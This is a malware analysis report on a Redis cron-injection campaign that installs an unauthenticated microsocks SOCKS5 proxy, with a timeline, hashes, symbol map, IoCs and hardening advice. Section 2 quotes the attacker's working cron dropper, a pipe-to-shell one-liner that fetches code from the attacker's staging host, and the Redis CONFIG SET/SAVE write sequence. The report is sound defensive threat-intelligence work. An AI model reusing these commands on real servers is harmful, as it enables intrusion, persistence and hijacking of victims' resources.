# 14 — Redis `a4hunt` / `.a4m2` (`microsocks` Proxyjacking)

> **Defensive note:** Static analysis and passive telemetry only. The original ELF binary is kept in quarantine (`chmod 0444`) in the local archive and is not distributed in the public repository.

---

## 1. Sample identifiers

| Field | Value |
|---|---|
| **Captured file name** | `f3a9f3c62cf1fb37_redis_microsocks.elf` |
| **Size** | `1,200,264` bytes (`1.14 MiB`) |
| **Format** | `ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, not stripped` |
| **SHA-256** | `f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0` |
| **SHA-1** | `04b2a5d184706947d6620374f57d4295bf8518a3` |
| **MD5** | `e83ea54141b53178c4bc4a4150a1e0e5` |
| **GNU BuildID (SHA-1)** | `d9aae1fd3b4c42378a3140906564a437b03fc534` |
| **Compiler (`.comment`)** | `GCC: (Ubuntu 11.4.0-1ubuntu1~22.04.3) 11.4.0` |
| **Compiled source (`STT_FILE`)** | `sockssrv.c` (`rofl0r/microsocks` v1.0.5+) |
| **Wave 3 stager** | `6e31b0b992be26ea_redis_d` (`523 B`, `#!/bin/sh`, SHA-256 `6e31b0b992be26ea1312473ebe5d1164e400f4dc077c258f084f21a7685f7ec8`) |
| **Wave 4 stager** | `64a1e3e32d2370e8_redis_d` (`1,006 B`, `#!/bin/sh`, SHA-256 `64a1e3e32d2370e8bbe428dd13cd5b114bc183a3456c67b5ce87b3b9515e5c0e`) |
| **VirusTotal** | https://www.virustotal.com/gui/file/f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0 |

### Main ELF sections (`32` sections in total)

| Section | VMA address | Offset | Size | Notes |
|---|---:|---:|---:|---|
| `.text` | `0x00401200` | `0x001200` | `0x0cca68` (`838,248 B`) | `~6 KB` application code (`0x401880`–`0x402fa0`), the rest is static `glibc` |
| `.rodata` | `0x004d0000` | `0x0d0000` | `0x01f514` (`128,276 B`) | `microsocks` strings at `0x4d0007`–`0x4d0594` |
| `.eh_frame` | `0x004ef518` | `0x0ef518` | `0x011388` (`70,536 B`) | Unwind metadata |

---

## 2. Attack telemetry and timeline (`2026-12-07`, Redis `6379/tcp`)

- **Source IP / Payload server**: `54.86.87[.]30` (`ec2-54-86-87-30.compute-1.amazonaws.com`, AWS `us-east-1`)
- **Staging URLs**: `hxxp://54.86.87[.]30:8899/microsocks` (ELF binary) and `hxxp://54.86.87[.]30:8899/d?p=23448` (wave 3 shell stager)

| Timestamp (UTC) | Phase | Observed Redis command |
|---|---|---|
| `16:06:35.976Z` | Recon | `INFO server` → `CONFIG GET dir` → `CONFIG GET dbfilename` |
| `16:06:42.238Z` | Wave 1 (`/etc/cron.d`) | `CONFIG SET dir /etc/cron.d` → `CONFIG SET dbfilename a4hunt` → `SET a4x <cron_v1>` → `SAVE` |
| `16:06:48.525Z` | Wave 1 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `CONFIG SET dbfilename root` → `SET a4x <cron_v1>` → `SAVE` |
| `16:06:55.713Z` | Wave 1 (`crontabs`) | `CONFIG SET dir /var/spool/cron/crontabs` → `CONFIG SET dbfilename root` → `SAVE` |
| `16:28:21.997Z` | Wave 2 (lockfile) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v2>` → `SAVE` |
| `16:28:28.045Z` | Wave 2 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `SET a4x <cron_v2>` → `SAVE` |
| `17:02:43.629Z` | Wave 3 (`/d?p=23448`) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` |
| `17:02:49.928Z` | Wave 3 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` |
| `17:02:56.221Z` | Wave 3 (`crontabs`) | `CONFIG SET dir /var/spool/cron/crontabs` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` |
| `18:51:20.594Z` | Wave 4 (`/d?p=23448` v2) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` (serves `1,006 B` stager) |
| `19:24:52.610Z` | Wave 4 (replay) | Same sequence on `/etc/cron.d`, `/var/spool/cron`, `/var/spool/cron/crontabs` |

### Evolution across waves 1 (`16:06Z`), 2 (`16:28Z`), 3 (`17:02Z`) and 4 (`18:51Z`)

- **Wave 1 (`pgrep` guard)**:
  ```sh
  SHELL=/bin/sh
  PATH=/usr/bin:/bin
  * * * * * root if ! pgrep -f 'a4m2 -p 23448' >/dev/null 2>&1; then \
    pkill -f 'a4m -p 23448' >/dev/null 2>&1; \
    F=/var/tmp/.a4m2; \
    (wget -qO $F hxxp://54.86.87[.]30:8899/microsocks || curl -fsS -o $F hxxp://54.86.87[.]30:8899/microsocks) >/dev/null 2>&1; \
    chmod +x $F 2>/dev/null; \
    for P in /var/tmp /root /opt /usr/local/bin /dev/shm /tmp; do \
      cp $F $P/.a4m2 2>/dev/null; chmod +x $P/.a4m2 2>/dev/null; \
      ( if command -v setsid >/dev/null 2>&1; then setsid $P/.a4m2 -p 23448 >/dev/null 2>&1 & \
        else nohup $P/.a4m2 -p 23448 >/dev/null 2>&1 & fi ); \
    done; fi
  ```
- **Wave 2 (sentinel file `M=/var/tmp/.a4m2.23448`)**: replaces `if ! pgrep -f 'a4m2 -p 23448'` with `M=/var/tmp/.a4m2.23448; if [ ! -f $M ]; then pkill -f '[.]a4m -p 23448' ...` + healthcheck `elif ! bash -c 'exec 3<>/dev/tcp/127.0.0.1/23448'`.
- **Wave 3 (dynamic stager `/d?p=23448`, `17:02Z`)**: reduces the cron line to a one-liner `(curl -fsS 'hxxp://54.86.87[.]30:8899/d?p=23448' 2>/dev/null || wget -qO- ...) | sh ; sleep 1 ; echo A4OK`. The route `/d?p=23448` generates a `#!/bin/sh` script ([`modules/04_wave3_stager.sh`](modules/04_wave3_stager.sh), `523 B`) that unifies the sentinel check and the healthcheck (`if [ ! -f $M ] || ! bash -c 'exec 3<>/dev/tcp/127.0.0.1/23448'`) and starts `.a4m2` with `setsid`.
- **Wave 4 (dynamic stager `/d?p=23448` v2, `18:51Z` / `19:24Z`)**: updates the server-side script on `/d?p=23448` ([`modules/05_wave4_stager.sh`](modules/05_wave4_stager.sh), `1,006 B`): adds `export no_proxy='*' NO_PROXY='*'` and `curl --noproxy '*'`, replaces the lockfile/bashism with a POSIX PIDfile (`M=/tmp/.a4m2.23448.pid` + `kill -0 $(cat $M)`), checks that the downloaded binary is `>= 30000` bytes with a fallback to `/var/tmp/.a4m2`, and in the loop over the 5 directories waits `sleep 0.4`, saving `$PID > $M` only if `kill -0 $PID` succeeds (excluding the copies that terminated with `EADDRINUSE`).
- **Operational analysis of the dropper**:
  - **`pgrep -f` bug in wave 1 (reproduced in the lab)**: `cron` runs the job via `sh -c "<line>"`, which already contains the string `a4m2 -p 23448`. Reproduced with `sh -c "pgrep -f 'prova -p 1' && echo TROVATO; sleep 0 # prova -p 1"`: `pgrep -f` matches the shell itself (`TROVATO`), making `! pgrep` always false and blocking the download. This explains the switch (22 minutes later) to the sentinel file `/var/tmp/.a4m2.23448` and the use of square brackets `[.]a4m` to avoid the self-match.
  - **Previous iteration (`.a4m`)**: `pkill -f 'a4m -p 23448'` / `'[.]a4m -p 23448'` aims to replace an earlier version of the same campaign (useful as a threat-hunting pivot).
  - **Effectiveness of the cron paths (spray-and-pray)**: `/var/spool/cron/root` (RHEL) and `/var/spool/cron/crontabs/root` (Debian/Ubuntu) are user crontabs and reject the username field `root` in the line `* * * * * root ...`; moreover Debian/Ubuntu requires `0600` permissions on `crontabs/` while Redis `SAVE` creates `0644` files. The only truly effective vector is **`/etc/cron.d/a4hunt`** (name without dots, otherwise ignored by `cron.d`), and only if Redis runs as `root`.
  - **Origin of the archived sample**: the staging server was already serving the binary at `16:06Z` (direct automated download by the collector at `16:06:42.998Z`, `0.76 s` after `CONFIG SET dir /etc/cron.d` / `SET a4x`, behavior of the sensor and not of the attacker). The wave 1 cron, because of the `pgrep -f` self-match, would never have reached the download branch on a real victim. Wave 2 (`16:28Z`) is the first whose cron would have downloaded and run the binary.
  - **HTTP fingerprint of the staging server**: `HEAD /microsocks` returns `501 Unsupported method ('HEAD')`, while `GET /microsocks` returns `200 OK` (`Server: a4 Python/3.10.12`, `Content-Type: application/octet-stream`, `Content-Length: 1200264`, no `Last-Modified` header), consistent with a custom `BaseHTTPRequestHandler` implementing only `do_GET`.
  - **Loop over the 6 directories (verified on `SO_REUSEADDR`)**: copies and runs `.a4m2` in `/var/tmp`, `/root`, `/opt`, `/usr/local/bin`, `/dev/shm`, `/tmp`. In `server_setup` (`0x402160`) the binary sets only `SO_REUSEADDR` (not `SO_REUSEPORT`): verified with a benign test socket that the second `bind()` on the same port in `LISTEN` fails with `errno 98` (`Address already in use` / `EADDRINUSE`), so only the first instance stays active (`perror("server_setup")` + `return 1` silenced by `>/dev/null 2>&1`) and the other 5 only provide redundancy on disk.
- **Impact**: `microsocks` is started **without `-u` or `-P`**, exposing an **unauthenticated SOCKS5 proxy on `0.0.0.0:23448`** (proxyjacking / traffic anonymization).

---

## 3. Static analysis and symbol map (`nm -n -S` + `objdump`)

The binary is not stripped: all 22 application functions/symbols take up only `~6 KB` and match upstream `rofl0r/microsocks` exactly (no backdoor, no C2 beacon, no hardcoded credentials).

| Address | Size | Symbol | Reconstructed module |
|---|---:|---|---|
| `0x401200` | `0x009` | `handshake.cold` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x401880` | `0x59a` | `main` | [01_main_and_cli.c](modules/01_main_and_cli.c) |
| `0x401f50` | `0x09b` | `resolve` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x401ff0` | `0x0d6` | `resolve_sa` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x4020d0` | `0x02a` | `bindtoip` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x402100` | `0x059` | `server_waitclient` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x402160` | `0x18f` | `server_setup` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x4022f0` | `0x097` | `is_in_authed_list` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402390` | `0x152` | `copyloop` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x4024f0` | `0x022` | `zero_arg` | [01_main_and_cli.c](modules/01_main_and_cli.c) |
| `0x402520` | `0x75c` | `handshake` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402c80` | `0x042` | `clientthread` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402cd0`–`0x402f40` | `0x2d0` | `sblist_*` (`10` fn) | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |

### Key strings in `.rodata` (`0x4d0007`–`0x4d0558`)

| VMA offset | String |
|---|---|
| `0x4d001b` | `0.0.0.0` |
| `0x4d0040` | `:1qb:t:i:p:u:P:w:` |
| `0x4d00a0` | `client[%d] %s: connected to %s:%d` |
| `0x4d00f0` | `MicroSocks SOCKS5 Server` |
| `0x4d0122` | `usage: microsocks -1 -q -t timeout -i listenip -p port -u user -P pass -b bindaddr -w ips` |
| `0x4d0500` | `error: user and pass must be used together` |
| `0x4d0558` | `error: -1/-w options must be used together with user/pass` |

---

## 4. IoCs, MITRE ATT&CK and mitigation

### Indicators of Compromise (IoC)

| Type | Indicator | Role |
|---|---|---|
| IPv4 | `54.86.87[.]30` | HTTP staging (`8899/tcp`) and Redis scanner (`6379/tcp`) |
| PTR | `ec2-54-86-87-30.compute-1.amazonaws.com` | AWS EC2 infrastructure (`us-east-1`) |
| URL / Port | `hxxp://54.86.87[.]30:8899/microsocks`, `hxxp://54.86.87[.]30:8899/d?p=23448` (`8899/tcp`) | Distribution of the `microsocks` binary and the dynamic wave 3 stager |
| HTTP Banner | `Server: a4 Python/3.10.12` (body `/` = `a4`) | Custom staging server on `:8899` |
| SHA-256 (ELF) | `f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0` | Static x86-64 ELF binary (`microsocks`) |
| SHA-256 (Script v3) | `6e31b0b992be26ea1312473ebe5d1164e400f4dc077c258f084f21a7685f7ec8` | Wave 3 shell stager (`/d?p=23448`, `523 B`) |
| SHA-256 (Script v4) | `64a1e3e32d2370e8bbe428dd13cd5b114bc183a3456c67b5ce87b3b9515e5c0e` | Wave 4 shell stager (`/d?p=23448`, `1,006 B`) |
| Redis Key | `a4x` | Key used to write the cron payloads via `SET a4x` |
| Host artifacts | `/etc/cron.d/a4hunt`, `/var/tmp/.a4m2`, `/var/tmp/.a4m2.23448`, `/tmp/.a4m2.23448.pid`, `.a4m` (v1), `23448/tcp` | Cron persistence, sentinel/PIDfile and SOCKS5 proxy |

### MITRE ATT&CK
- **`T1190`** (Exploit Public-Facing Application) — Redis exposed without authentication.
- **`T1053.003`** (Scheduled Task/Job: Cron) — `CONFIG SET dir /etc/cron.d` + `SAVE` to `a4hunt`.
- **`T1105`** (Ingress Tool Transfer) — Binary download from `:8899/microsocks` via `wget`/`curl`.
- **`T1059.004`** (Command and Scripting Interpreter: Unix Shell) — Dropper execution and `/dev/tcp` healthcheck via `/bin/sh` and `bash`.
- **`T1564.001`** (Hide Artifacts: Hidden Files and Directories) — Dotfiles `.a4m2`, `.a4m2.23448` and `.a4m` (v1) in 6 system directories.
- **`T1496`** (Resource Hijacking) — Proxyjacking via `microsocks` open on `0.0.0.0:23448`.

### Hardening & Detection
- Do not run Redis as `root`, keep `protected-mode yes`, bind to `127.0.0.1`, set `requirepass` / ACL and disable `CONFIG` (`rename-command CONFIG ""`).
- **YARA**: [`../yara/redis_a4hunt_microsocks.yar`](../../../../yara/redis_a4hunt_microsocks.yar).
- **Network Detection**: monitor `CONFIG SET dir /etc/cron.d` on `6379/tcp`, outbound connections from Redis hosts to `8899/tcp` and inbound SOCKS5 handshakes (`05 01 00`) on `23448/tcp`.

## Decompilation

Ghidra 11.4.3 (headless, script `script/DecompileFiltered.java`), then `clean_c.py`: removed Ghidra's WARNING comments and, where indicated, the library functions.

| File in `decompiled/` | Size | Contents |
|---|---:|---|
| `microsocks_x64.c` | 483 KB | full Ghidra export |
| `microsocks_x64.function_index.tsv` | 7 KB | address, lines, name |
| `microsocks_x64.main_functions.c` | 27 KB | selection of main functions |

Open-source program (microsocks) compiled statically; with symbols. The libc functions were discarded.
